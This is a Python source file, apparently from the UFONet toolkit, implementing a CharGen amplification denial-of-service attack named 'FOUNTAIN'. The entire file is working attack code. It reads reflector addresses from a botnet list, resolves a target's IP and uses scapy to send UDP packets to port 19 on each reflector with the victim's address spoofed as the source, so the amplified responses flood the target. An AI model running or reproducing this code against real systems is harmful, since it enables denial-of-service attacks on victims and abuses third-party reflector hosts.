#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

chargen_file = "botnet/chargen.txt"

# UFONet CharGen Amplification (FOUNTAIN) - amp factor ~358x (RFC 864)
def fountainize(ip, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        from core._botnet import load_botnet_file, warn_placeholders
        reflectors, _empty, _all_placeholder = load_botnet_file(chargen_file)
        if _empty:
            print("[Error] [AI] [FOUNTAIN] botnet/chargen.txt is empty -> [Aborting!]")
            return
        if _all_placeholder:
            warn_placeholders("FOUNTAIN", chargen_file, kind="chargen")
            return
        payload = b'\x00'
        for x in range(int(rounds)):
            cfg.pace()
            n += 1
            print("[Info] [AI] [FOUNTAIN] Opening 'spout' ["+str(n)+"] and flooding! -> [SLOWING!]")
            for r in reflectors:
                try:
                    sport = random.randint(2000, 65535)
                    packet = IP(dst=r, src=ip) / UDP(sport=sport, dport=19) / Raw(load=payload)
                    send(packet, verbose=0)
                    print("[Info] [AI] [FOUNTAIN] Open 'spout' ["+str(n)+"] IS INTERACTING WITH ["+r+"] -> [AMPLIFYING!]")
                except Exception:
                    print("[Info] [AI] [FOUNTAIN] Open 'spout' ["+str(n)+"] FAILED to reach ["+r+"] -> [PASSING!]")
    except Exception:
        print("[Error] [AI] [FOUNTAIN] Failing to engage... -> Is still target online? -> [Checking!]")

class CHARGEN(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] CharGen Amplification (FOUNTAIN) is ready to fire: [", rounds, "spouts ]")
        target = target_host_port(target)[0]
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [FOUNTAIN] " + str(_gate))
            return
        fountainize(ip, rounds, cfg)
